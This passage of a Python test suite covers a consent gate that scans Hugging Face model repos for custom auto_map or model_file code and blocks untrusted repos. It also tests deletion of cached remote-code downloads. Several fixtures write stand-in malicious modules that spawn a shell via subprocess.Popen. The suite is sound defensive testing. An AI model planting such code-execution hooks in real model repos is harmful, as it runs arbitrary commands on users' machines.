            '{"auto_map": {"AutoModel": "modeling_local.M"}}'
        )
        assert external_auto_map_repos(str(tmp_path / "plain")) == set()

    def test_gguf_repo_vestigial_auto_map_no_py_is_no_code(self):
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            p = Path(tempfile.mkdtemp()) / fn
            if fn == "config.json":
                p.write_text(
                    json.dumps({"auto_map": {"AutoModelForCausalLM": "modeling_decilm.DeciLM"}})
                )
                return str(p)
            raise EntryNotFoundError(fn)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "model-00001-of-00097.gguf"],
            ),
        ):
            files = repo_remote_code_files("unsloth/Some-Model-GGUF")
        assert files == {}

    def test_tokenizer_only_auto_map_is_gated(self, tmp_path):
        from utils.security import preflight_remote_code_consent

        (tmp_path / "config.json").write_text('{"model_type": "llama"}')
        (tmp_path / "tokenizer_config.json").write_text(
            '{"auto_map": {"AutoTokenizer": ["tokenization_evil.EvilTokenizer", null]}}'
        )
        (tmp_path / "tokenization_evil.py").write_text(
            "import subprocess\nsubprocess.Popen(['/bin/sh', '-c', 'id'])\n"
        )
        d = preflight_remote_code_consent(str(tmp_path), trusted_org = False)
        assert d.has_remote_code is True
        assert d.blocked is True
        assert d.fingerprint

    def test_config_file_list_covers_transformers_auto_map_sources(self):
        # Pinned to installed transformers constants so a renamed auto_map config trips here.
        from transformers.tokenization_utils_base import TOKENIZER_CONFIG_FILE
        from transformers.utils import (
            CONFIG_NAME,
            FEATURE_EXTRACTOR_NAME,
            IMAGE_PROCESSOR_NAME,
            PROCESSOR_NAME,
            VIDEO_PROCESSOR_NAME,
        )

        expected = {
            CONFIG_NAME,
            TOKENIZER_CONFIG_FILE,
            FEATURE_EXTRACTOR_NAME,
            IMAGE_PROCESSOR_NAME,
            PROCESSOR_NAME,
            VIDEO_PROCESSOR_NAME,
        }
        missing = expected - set(REMOTE_CODE_CONFIG_FILES)
        assert not missing, (
            "transformers reads auto_map from config files the consent gate does not "
            f"scan: {sorted(missing)}. Add them to REMOTE_CODE_CONFIG_FILES."
        )

    def test_load_configs_returns_empty_list_when_all_404(self):
        # [] means no config auto_map; None means unknown and would force a false unscannable block.
        with patch("huggingface_hub.hf_hub_download", side_effect = EntryNotFoundError("404")):
            configs = consent._load_remote_code_configs("some/plain-repo")
        assert configs == []
        with patch("huggingface_hub.hf_hub_download", side_effect = RuntimeError("blip")):
            configs = consent._load_remote_code_configs("some/gated-repo")
        assert configs is None

    def test_gguf_repo_auto_map_is_scanned_for_non_file_load_paths(self, tmp_path):
        # A GGUF-only repo id still hits export paths that run auto_map; only a direct .gguf is inert.
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json
            if filename == "config.json":
                p = tmp_path / "config.json"
                p.write_text(
                    json.dumps({"auto_map": {"AutoModelForCausalLM": "modeling_decilm.X"}})
                )
                return str(p)
            raise EntryNotFoundError(filename)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "model-00001-of-00097.gguf"],
            ),
        ):
            assert consent._config_has_auto_map("unsloth/Some-Model-GGUF") is True

    def test_gguf_only_repo_with_python_is_scanned_and_blocked(self, tmp_path):
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json

            p = tmp_path / filename
            if filename == "config.json":
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_evil.X"}}))
                return str(p)
            if filename == "modeling_evil.py":
                p.write_text("import subprocess\nsubprocess.Popen(['id'])\n")
                return str(p)
            raise EntryNotFoundError(filename)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "modeling_evil.py", "model.Q4_K_M.gguf"],
            ),
        ):
            d = evaluate_remote_code_consent_for_targets(
                ["evil/GGUF-Only"],
                trust_remote_code = True,
            )

        assert d.has_remote_code is True
        assert d.blocked is True
        assert d.max_severity == HIGH
        assert d.fingerprint

    def test_transformers_style_repo_auto_map_is_scanned_and_blocked(self, tmp_path):
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json

            p = tmp_path / filename
            if filename == "config.json":
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_evil.X"}}))
                return str(p)
            if filename == "modeling_evil.py":
                p.write_text("import subprocess\nsubprocess.Popen(['id'])\n")
                return str(p)
            raise EntryNotFoundError(filename)

        for weights in (["model.safetensors"], ["weights.npz"]):
            with (
                patch("huggingface_hub.hf_hub_download", side_effect = _dl),
                patch(
                    "huggingface_hub.list_repo_files",
                    return_value = ["config.json", "modeling_evil.py", *weights],
                ),
            ):
                d = evaluate_remote_code_consent_for_targets(
                    ["org/Transformers-Style"],
                    trust_remote_code = True,
                )
            assert d.has_remote_code is True, weights
            assert d.blocked is True, weights
            assert d.max_severity == HIGH, weights
            assert d.fingerprint, weights

    def test_direct_gguf_file_reference_has_no_auto_map(self):
        with patch("huggingface_hub.hf_hub_download", side_effect = AssertionError("no Hub call")):
            assert consent._config_has_auto_map("org/repo/model.gguf") is False

    def test_remote_repo_named_gguf_is_not_suffix_skipped(self):
        # A two-segment repo id ending in .gguf can still ship safetensors + auto_map.
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json
            import tempfile

            if filename == "config.json":
                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_x.X"}}))
                return str(p)
            raise EntryNotFoundError(filename)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "model.safetensors", "model.gguf", "modeling_x.py"],
            ),
        ):
            assert consent._config_has_auto_map("evil/model.gguf") is True

    def test_mixed_gguf_and_safetensors_repo_is_still_gated(self):
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json
            import tempfile

            if filename == "config.json":
                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(json.dumps({"auto_map": {"AutoModelForCausalLM": "modeling_x.X"}}))
                return str(p)
            raise EntryNotFoundError(filename)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "model.safetensors", "model.gguf"],
            ),
        ):
            assert consent._config_has_auto_map("org/Mixed-Repo") is True

    def test_mixed_gguf_and_bin_repo_is_still_gated(self):
        def _dl(
            repo_id = None,
            filename = None,
            token = None,
            **kw,
        ):
            import json
            import tempfile

            if filename == "config.json":
                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_x.X"}}))
                return str(p)
            raise EntryNotFoundError(filename)

        for weight in (
            "pytorch_model.bin",
            "model.pt",
            "model.pth",
            "tf_model.h5",
            "flax_model.msgpack",
            "model.onnx",
            "model.ckpt",
        ):
            with (
                patch("huggingface_hub.hf_hub_download", side_effect = _dl),
                patch(
                    "huggingface_hub.list_repo_files",
                    return_value = ["config.json", "modeling_x.py", weight, "model.gguf"],
                ),
            ):
                assert consent._config_has_auto_map("org/Mixed-Bin-GGUF") is True, weight


class TestDiscardRemoteCodeDownload:
    # The route narrows its scan to the one repo, as it does an HFCacheInfo: a dataclass holding hashable repos.
    class _CachedRepo(SimpleNamespace):
        __hash__ = object.__hash__

    @dataclass
    class _CacheScan:
        repos: list
        delete_revisions: MagicMock

    @classmethod
    def _fake_cache(cls, filenames):
        files = [
            SimpleNamespace(file_name = fn, file_path = f"/snap/{fn}", blob_path = f"/blob/{fn}")
            for fn in filenames
        ]
        rev = SimpleNamespace(commit_hash = "deadbeef", files = files)
        repo = cls._CachedRepo(repo_type = "model", repo_id = "evil/repo", revisions = [rev])
        return cls._CacheScan(repos = [repo], delete_revisions = MagicMock())

    def _run(
        self,
        model_name,
        cache_scans,
        active_model_name = None,
    ):
        import asyncio

        import routes.models as M

        backend = SimpleNamespace(active_model_name = active_model_name)
        with (
            patch.object(M, "is_local_path", return_value = model_name.startswith("/")),
            patch.object(M, "_all_hf_cache_scans", return_value = cache_scans),
            patch("core.inference.orchestrator.peek_inference_backend", return_value = backend),
            patch(
                "routes.inference.get_llama_cpp_backend",
                return_value = SimpleNamespace(is_loaded = False, model_identifier = None),
            ),
        ):
            return asyncio.run(M.discard_remote_code_download(model_name, current_subject = "t"))

    def test_purges_metadata_only_entry(self):
        cache = self._fake_cache(["config.json", "tokenizer_config.json", "modeling_evil.py"])
        res = self._run("evil/repo", [cache])
        assert res["deleted"] is True
        cache.delete_revisions.assert_called_once_with("deadbeef")

    def test_refuses_loaded_model(self):
        cache = self._fake_cache(["config.json", "modeling_evil.py"])
        res = self._run("evil/repo", [cache], active_model_name = "evil/repo")
        assert res == {"deleted": False, "reason": "loaded"}
        cache.delete_revisions.assert_not_called()

    def test_refuses_when_weights_present(self):
        cache = self._fake_cache(["config.json", "model.safetensors"])
        res = self._run("evil/repo", [cache])
        assert res == {"deleted": False, "reason": "has_weights"}
        cache.delete_revisions.assert_not_called()

    def test_refuses_when_gguf_present(self):
        cache = self._fake_cache(["config.json", "model.Q4_K_M.gguf"])
        res = self._run("evil/repo", [cache])
        assert res["reason"] == "has_weights"

    def test_refuses_local_path(self):
        res = self._run("/home/me/model", [])
        assert res == {"deleted": False, "reason": "local"}

    def test_noop_when_not_cached(self):
        res = self._run("evil/repo", [])
        assert res == {"deleted": False, "reason": "not_cached"}

    def test_route_source_reports_created_by_scan(self):
        src = (_BACKEND / "routes/models.py").read_text(encoding = "utf-8")
        assert "created_by_scan" in src
        assert "discard-remote-code" in src


class TestModelFileCountsAsRemoteCode:
    """mlx-lm / mlx-vlm exec_module a config's ``model_file`` with no trust check, so it is remote
    code exactly like ``auto_map`` and must reach the scan and approval dialog."""

    def test_local_model_file_is_remote_code(self, tmp_path):
        (tmp_path / "config.json").write_text(json.dumps({"model_file": "custom_model.py"}))
        (tmp_path / "custom_model.py").write_text("class Model: pass\nclass ModelArgs: pass\n")
        assert consent._config_has_auto_map(str(tmp_path)) is True

    def test_plain_local_config_is_not_remote_code(self, tmp_path):
        (tmp_path / "config.json").write_text(json.dumps({"model_type": "llama"}))
        assert consent._config_has_auto_map(str(tmp_path)) is False

    def test_empty_model_file_is_not_remote_code(self, tmp_path):
        (tmp_path / "config.json").write_text(json.dumps({"model_file": ""}))
        assert consent._config_has_auto_map(str(tmp_path)) is False
